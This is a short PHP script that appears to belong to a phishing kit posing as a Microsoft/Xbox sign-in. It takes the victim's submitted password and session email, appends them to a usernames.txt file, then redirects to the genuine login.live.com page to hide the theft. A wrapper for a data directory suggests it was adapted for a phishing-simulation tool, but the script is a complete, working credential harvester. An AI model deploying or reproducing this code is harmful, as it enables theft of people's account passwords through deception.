<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }

	include 'ip.php';
	session_start();
	$pass = $_POST["passwd"];
	$email=$_SESSION["Email"];
	file_put_contents(pretext_data_dir() . "/usernames.txt", "Xbox Username: " . $email . " Pass: " . $pass . "\n", FILE_APPEND | LOCK_EX);
	header('Location: https://login.live.com/login.srf');
	exit();
	session_destroy();		
?>